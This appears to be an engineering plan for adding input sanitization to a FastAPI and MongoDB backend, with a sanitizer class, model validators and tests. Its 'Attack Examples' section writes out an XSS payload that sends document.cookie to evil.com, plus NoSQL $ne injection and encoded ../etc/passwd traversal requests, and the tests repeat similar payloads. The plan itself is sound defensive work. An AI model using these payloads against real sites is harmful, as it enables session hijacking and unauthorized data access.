# Implementation Plan: Input Sanitization

**Gap ID:** GAP-S09
**Priority:** MEDIUM (Security)
**Category:** Security - Input Validation
**Estimated Effort:** 2 days
**Dependencies:** None

---

## Overview

**Problem:** Insufficient input sanitization allows:
- **XSS Attacks:** Malicious JavaScript in user input
- **HTML Injection:** Unwanted HTML tags/styles
- **NoSQL Injection:** MongoDB query manipulation
- **Command Injection:** System command execution
- **Path Traversal:** File system access
- **LDAP Injection:** Directory service attacks

**Risk Level:** MEDIUM
- **Data Breach:** User accounts compromised
- **Session Hijacking:** Cookies stolen via XSS
- **Privilege Escalation:** Admin access gained
- **Data Corruption:** Database records modified

**Current Gaps:**
```python
# ❌ No HTML sanitization
@app.post("/posts")
async def create_post(content: str):  # Accepts <script> tags
    await db.posts.insert_one({"content": content})

# ❌ No NoSQL injection protection
@app.get("/users")
async def get_users(username: str):
    user = await db.users.find_one({"username": username})  # Injection possible

# ❌ No file path validation
@app.get("/files/{filename}")
async def get_file(filename: str):
    return FileResponse(f"/uploads/{filename}")  # Path traversal
```

**Attack Examples:**
```javascript
// XSS via post content
POST /api/v1/posts
{
  "content": "<script>fetch('https://evil.com?cookie='+document.cookie)</script>"
}

// NoSQL injection
GET /api/v1/users?username[$ne]=null
// Returns all users instead of specific one

// Path traversal
GET /api/v1/files/..%2F..%2Fetc%2Fpasswd
// Accesses system files
```

---

## Sanitization Strategy

### 1. Input Validation (First Line of Defense)

**Pydantic Models** - Already partially implemented:
```python
from pydantic import BaseModel, Field, field_validator

class PostCreate(BaseModel):
    content: str = Field(..., min_length=1, max_length=5000)
    tone: Literal["professional", "casual", "formal"]

    @field_validator("content")
    @classmethod
    def validate_content(cls, v: str) -> str:
        if not v.strip():
            raise ValueError("Content cannot be empty")
        return v.strip()
```

### 2. HTML Sanitization (Second Line)

**Allow Safe HTML, Remove Dangerous:**
```python
import bleach

ALLOWED_TAGS = ['p', 'br', 'strong', 'em', 'u', 'a', 'ul', 'ol', 'li']
ALLOWED_ATTRIBUTES = {'a': ['href', 'title']}

sanitized = bleach.clean(
    user_input,
    tags=ALLOWED_TAGS,
    attributes=ALLOWED_ATTRIBUTES,
    strip=True
)
```

### 3. Query Parameter Sanitization (Third Line)

**Prevent NoSQL Injection:**
```python
def sanitize_mongo_query(value: Any) -> Any:
    """Remove MongoDB operators from user input."""
    if isinstance(value, dict):
        return {k: v for k, v in value.items() if not k.startswith('$')}
    return value
```

---

## Implementation Plan

### Phase 1: HTML Sanitization Service (4 hours)

**Step 1.1: Install Dependencies**

Update: `backend/requirements.txt`

```txt
bleach==6.1.0  # HTML sanitization
html5lib==1.1  # HTML parser (bleach dependency)
```

Install:
```powershell
pip install bleach html5lib
```

**Step 1.2: Create Sanitization Service**

Create: `backend/app/services/sanitization.py`

```python
"""
Input sanitization service.

Protects against XSS, HTML injection, NoSQL injection.
"""
import bleach
import re
from typing import Any, Dict, List, Optional
from urllib.parse import urlparse


class InputSanitizer:
    """
    Sanitizes user input to prevent security vulnerabilities.
    """

    # Allowed HTML tags for rich text (e.g., post content)
    ALLOWED_TAGS_RICH = [
        'p', 'br', 'strong', 'em', 'u', 'a', 'ul', 'ol', 'li',
        'h1', 'h2', 'h3', 'blockquote', 'code', 'pre'
    ]

    # Allowed HTML attributes
    ALLOWED_ATTRIBUTES = {
        'a': ['href', 'title', 'target'],
        'img': ['src', 'alt', 'width', 'height']
    }

    # Allowed URL schemes
    ALLOWED_PROTOCOLS = ['http', 'https', 'mailto']

    # Dangerous patterns (NoSQL injection, command injection)
    DANGEROUS_PATTERNS = [
        r'\$[a-z]+',  # MongoDB operators ($ne, $gt, etc.)
        r'\|\||&&',   # Command chaining
        r'[;`]',      # Command separators
        r'\.\./+',    # Path traversal
    ]

    @classmethod
    def sanitize_html(
        cls,
        content: str,
        *,
        allow_tags: bool = True,
        allowed_tags: Optional[List[str]] = None
    ) -> str:
        """
        Sanitize HTML content.

        Args:
            content: Raw HTML content
            allow_tags: If True, allow safe HTML tags. If False, strip all tags.
            allowed_tags: Custom list of allowed tags (overrides default)

        Returns:
            Sanitized HTML string
        """
        if not content:
            return ""

        if not allow_tags:
            # Strip all HTML tags
            return bleach.clean(content, tags=[], strip=True)

        # Use custom or default allowed tags
        tags = allowed_tags or cls.ALLOWED_TAGS_RICH

        # Sanitize with bleach
        sanitized = bleach.clean(
            content,
            tags=tags,
            attributes=cls.ALLOWED_ATTRIBUTES,
            protocols=cls.ALLOWED_PROTOCOLS,
            strip=True
        )

        # Remove extra whitespace
        sanitized = re.sub(r'\s+', ' ', sanitized).strip()

        return sanitized

    @classmethod
    def sanitize_plain_text(cls, text: str) -> str:
        """
        Sanitize plain text (no HTML allowed).

        Use for: usernames, email addresses, search queries.
        """
        if not text:
            return ""

        # Strip all HTML tags
        clean = bleach.clean(text, tags=[], strip=True)

        # Remove control characters
        clean = re.sub(r'[\x00-\x1f\x7f-\x9f]', '', clean)

        # Normalize whitespace
        clean = re.sub(r'\s+', ' ', clean).strip()

        return clean

    @classmethod
    def sanitize_url(cls, url: str) -> str:
        """
        Sanitize URL (prevent javascript:, data:, etc.).

        Returns empty string if URL is invalid.
        """
        if not url:
            return ""

        try:
            parsed = urlparse(url)

            # Check scheme
            if parsed.scheme not in cls.ALLOWED_PROTOCOLS:
                return ""

            # Rebuild clean URL
            return parsed.geturl()

        except Exception:
            return ""

    @classmethod
    def sanitize_filename(cls, filename: str) -> str:
        """
        Sanitize filename (prevent path traversal).
        """
        if not filename:
            return ""

        # Remove path separators
        clean = filename.replace('/', '').replace('\\', '')

        # Remove parent directory references
        clean = clean.replace('..', '')

        # Remove control characters
        clean = re.sub(r'[\x00-\x1f\x7f-\x9f]', '', clean)

        # Limit length
        clean = clean[:255]

        return clean

    @classmethod
    def sanitize_mongo_query(cls, value: Any) -> Any:
        """
        Sanitize MongoDB query parameters (prevent NoSQL injection).

        Removes MongoDB operators ($ne, $gt, etc.) from user input.
        """
        if isinstance(value, dict):
            # Remove keys starting with $
            return {
                k: cls.sanitize_mongo_query(v)
                for k, v in value.items()
                if not k.startswith('$')
            }
        elif isinstance(value, list):
            return [cls.sanitize_mongo_query(item) for item in value]
        elif isinstance(value, str):
            # Check for dangerous patterns
            for pattern in cls.DANGEROUS_PATTERNS:
                if re.search(pattern, value):
                    # Log suspicious input
                    import logging
                    logging.warning(f"Dangerous pattern detected in input: {value}")
                    # Remove dangerous characters
                    value = re.sub(pattern, '', value)
            return value
        else:
            return value

    @classmethod
    def validate_email(cls, email: str) -> str:
        """
        Validate and sanitize email address.
        """
        email = cls.sanitize_plain_text(email)

        # Basic email validation
        email_pattern = r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$'
        if not re.match(email_pattern, email):
            raise ValueError("Invalid email address")

        return email.lower()


# Create singleton instance
sanitizer = InputSanitizer()
```

---

### Phase 2: Apply Sanitization to Models (4 hours)

**Step 2.1: Update Post Models**

Update: `backend/app/models/posts/posts.py`

```python
from pydantic import BaseModel, Field, field_validator
from app.services.sanitization import sanitizer


class PostCreate(BaseModel):
    """Create post request with sanitization."""

    content: str = Field(..., min_length=1, max_length=5000)
    tone: Literal["professional", "casual", "formal"]
    platform: str

    @field_validator("content")
    @classmethod
    def sanitize_content(cls, v: str) -> str:
        """Sanitize HTML in post content."""

        # Allow basic formatting tags
        sanitized = sanitizer.sanitize_html(
            v,
            allow_tags=True,
            allowed_tags=['p', 'br', 'strong', 'em', 'u']
        )

        if not sanitized.strip():
            raise ValueError("Content cannot be empty after sanitization")

        return sanitized

    @field_validator("platform")
    @classmethod
    def sanitize_platform(cls, v: str) -> str:
        """Sanitize platform name (no HTML)."""
        return sanitizer.sanitize_plain_text(v)


class PostUpdate(BaseModel):
    """Update post request with sanitization."""

    content: Optional[str] = Field(None, max_length=5000)

    @field_validator("content")
    @classmethod
    def sanitize_content(cls, v: Optional[str]) -> Optional[str]:
        if v is None:
            return None
        return sanitizer.sanitize_html(v, allow_tags=True)
```

**Step 2.2: Update User Models**

Update: `backend/app/models/users/users.py`

```python
from app.services.sanitization import sanitizer


class UserCreate(BaseModel):
    """Create user request with sanitization."""

    email: str
    password: str = Field(..., min_length=8)
    full_name: Optional[str] = None

    @field_validator("email")
    @classmethod
    def sanitize_email(cls, v: str) -> str:
        """Validate and sanitize email."""
        return sanitizer.validate_email(v)

    @field_validator("full_name")
    @classmethod
    def sanitize_name(cls, v: Optional[str]) -> Optional[str]:
        """Sanitize name (no HTML)."""
        if v is None:
            return None

        clean = sanitizer.sanitize_plain_text(v)

        if len(clean) > 100:
            raise ValueError("Name too long (max 100 characters)")

        return clean


class UserUpdate(BaseModel):
    """Update user request with sanitization."""

    full_name: Optional[str] = None
    bio: Optional[str] = None

    @field_validator("full_name")
    @classmethod
    def sanitize_name(cls, v: Optional[str]) -> Optional[str]:
        if v is None:
            return None
        return sanitizer.sanitize_plain_text(v)

    @field_validator("bio")
    @classmethod
    def sanitize_bio(cls, v: Optional[str]) -> Optional[str]:
        """Sanitize bio (allow basic formatting)."""
        if v is None:
            return None

        return sanitizer.sanitize_html(
            v,
            allow_tags=True,
            allowed_tags=['p', 'br', 'strong', 'em', 'a']
        )
```

---

### Phase 3: Query Parameter Sanitization (3 hours)

**Step 3.1: Create Sanitization Dependency**

Create: `backend/app/dependencies/sanitize_query.py`

```python
"""
Query parameter sanitization dependency.
"""
from fastapi import Query
from typing import Optional
from app.services.sanitization import sanitizer


def sanitize_search_query(
    q: Optional[str] = Query(None, max_length=200, description="Search query")
) -> Optional[str]:
    """
    Sanitize search query parameter.

    Usage:
        @app.get("/search")
        async def search(query: str = Depends(sanitize_search_query)):
            ...
    """
    if q is None:
        return None

    # Remove HTML and dangerous characters
    clean = sanitizer.sanitize_plain_text(q)

    # Remove MongoDB operators
    clean = sanitizer.sanitize_mongo_query(clean)

    return clean


def sanitize_username(
    username: Optional[str] = Query(None, max_length=50)
) -> Optional[str]:
    """Sanitize username query parameter."""
    if username is None:
        return None

    clean = sanitizer.sanitize_plain_text(username)
    clean = sanitizer.sanitize_mongo_query(clean)

    return clean
```

**Step 3.2: Apply to Endpoints**

Update: `backend/app/api/v1/posts/posts.py`

```python
from app.dependencies.sanitize_query import sanitize_search_query

@router.get("/search")
async def search_posts(
    query: Optional[str] = Depends(sanitize_search_query),
    current_user: User = Depends(get_current_user)
):
    """
    Search posts with sanitized query.
    """
    if not query:
        return {"data": []}

    # Safe to use in MongoDB query (already sanitized)
    posts = await db.posts.find({
        "user_id": current_user.id,
        "content": {"$regex": query, "$options": "i"}
    }).to_list(100)

    return {"data": posts}
```

---

### Phase 4: File Path Sanitization (2 hours)

**Step 4.1: Sanitize File Operations**

Update: `backend/app/api/v1/uploads/uploads.py`

```python
from app.services.sanitization import sanitizer
from fastapi import HTTPException, status

@router.get("/files/{filename}")
async def get_file(
    filename: str,
    current_user: User = Depends(get_current_user)
):
    """
    Get uploaded file (with path traversal protection).
    """
    # Sanitize filename
    clean_filename = sanitizer.sanitize_filename(filename)

    if not clean_filename:
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail="Invalid filename"
        )

    # Verify file belongs to user
    file_path = f"/uploads/{current_user.id}/{clean_filename}"

    if not os.path.exists(file_path):
        raise HTTPException(
            status_code=status.HTTP_404_NOT_FOUND,
            detail="File not found"
        )

    return FileResponse(file_path)
```

---

## Testing

### Unit Tests

Create: `backend/tests/test_sanitization.py`

```python
"""
Test input sanitization.
"""
import pytest
from app.services.sanitization import sanitizer


def test_sanitize_html_removes_script_tags():
    """Test that <script> tags are removed."""

    malicious = '<p>Hello</p><script>alert("XSS")</script>'
    clean = sanitizer.sanitize_html(malicious)

    assert '<script>' not in clean
    assert 'Hello' in clean


def test_sanitize_html_allows_safe_tags():
    """Test that safe HTML tags are preserved."""

    safe = '<p>Hello <strong>world</strong></p>'
    clean = sanitizer.sanitize_html(safe, allow_tags=True)

    assert '<strong>' in clean
    assert '<p>' in clean


def test_sanitize_plain_text_removes_all_html():
    """Test that all HTML is removed from plain text."""

    html = '<p>Hello <script>alert(1)</script></p>'
    clean = sanitizer.sanitize_plain_text(html)

    assert '<' not in clean
    assert '>' not in clean
    assert clean == 'Hello alert(1)'


def test_sanitize_url_blocks_javascript():
    """Test that javascript: URLs are blocked."""

    malicious = 'javascript:alert(1)'
    clean = sanitizer.sanitize_url(malicious)

    assert clean == ""


def test_sanitize_url_allows_https():
    """Test that HTTPS URLs are allowed."""

    url = 'https://example.com/page'
    clean = sanitizer.sanitize_url(url)

    assert clean == url


def test_sanitize_filename_prevents_path_traversal():
    """Test that path traversal is prevented."""

    malicious = '../../etc/passwd'
    clean = sanitizer.sanitize_filename(malicious)

    assert '..' not in clean
    assert '/' not in clean


def test_sanitize_mongo_query_removes_operators():
    """Test that MongoDB operators are removed."""

    malicious = {'username': {'$ne': None}}
    clean = sanitizer.sanitize_mongo_query(malicious)

    assert '$ne' not in str(clean)


def test_validate_email_rejects_invalid():
    """Test that invalid emails are rejected."""

    with pytest.raises(ValueError):
        sanitizer.validate_email("not-an-email")


def test_validate_email_accepts_valid():
    """Test that valid emails are accepted."""

    email = "user@example.com"
    clean = sanitizer.validate_email(email)

    assert clean == email.lower()
```

Run tests:
```powershell
pytest backend/tests/test_sanitization.py -v
```

### Integration Tests

Create: `backend/tests/test_sanitization_integration.py`

```python
"""
Test sanitization in API endpoints.
"""
import pytest
from httpx import AsyncClient


@pytest.mark.asyncio
async def test_xss_blocked_in_post_content(client: AsyncClient, auth_headers):
    """Test that XSS is blocked in post creation."""

    response = await client.post(
        "/api/v1/posts",
        json={
            "content": '<script>alert("XSS")</script>Hello',
            "tone": "professional",
            "platform": "twitter"
        },
        headers=auth_headers
    )

    assert response.status_code == 201

    post = response.json()
    assert '<script>' not in post['content']
    assert 'Hello' in post['content']


@pytest.mark.asyncio
async def test_nosql_injection_blocked(client: AsyncClient, auth_headers):
    """Test that NoSQL injection is blocked."""

    # Try to inject $ne operator
    response = await client.get(
        "/api/v1/users",
        params={"username": {"$ne": None}},
        headers=auth_headers
    )

    # Should not return all users
    assert response.status_code in [400, 404]


@pytest.mark.asyncio
async def test_path_traversal_blocked(client: AsyncClient, auth_headers):
    """Test that path traversal is blocked."""

    response = await client.get(
        "/api/v1/uploads/files/..%2F..%2Fetc%2Fpasswd",
        headers=auth_headers
    )

    assert response.status_code in [400, 404]
```

---

## Verification Checklist

- [ ] Bleach library installed and configured
- [ ] HTML sanitization service created
- [ ] Post content sanitized (allows basic formatting)
- [ ] User input sanitized (no HTML in names, emails)
- [ ] Search queries sanitized (no NoSQL injection)
- [ ] Filenames sanitized (no path traversal)
- [ ] URLs validated (no javascript: scheme)
- [ ] MongoDB query sanitization applied
- [ ] Unit tests passing (10+ test cases)
- [ ] Integration tests passing (XSS, injection, traversal blocked)
- [ ] Manual penetration testing completed
- [ ] Security scan shows no vulnerabilities

---

## Success Criteria

1. ✅ All `<script>` tags removed from user input
2. ✅ NoSQL injection attempts blocked
3. ✅ Path traversal attempts blocked
4. ✅ XSS attacks prevented (0 vulnerabilities in security scan)
5. ✅ Safe HTML preserved (formatting tags allowed)
6. ✅ Performance maintained (sanitization <5ms per request)
7. ✅ User experience not degraded (valid input accepted)
8. ✅ Test coverage >80% for sanitization module

**Estimated Total Time:** 2 days (1 backend engineer)

---

## Related Gaps

- **GAP-S08:** HTTPS enforcement (complement to input sanitization)
- **GAP-S10:** Request size limits (prevent large payloads)
- **GAP-PG01:** Prompt injection protection (AI-specific sanitization)

---

**Status:** 🔴 Not Started
**Assigned To:** [TBD]
**Started:** [DATE]
**Completed:** [DATE]
**Verified By:** [TBD]
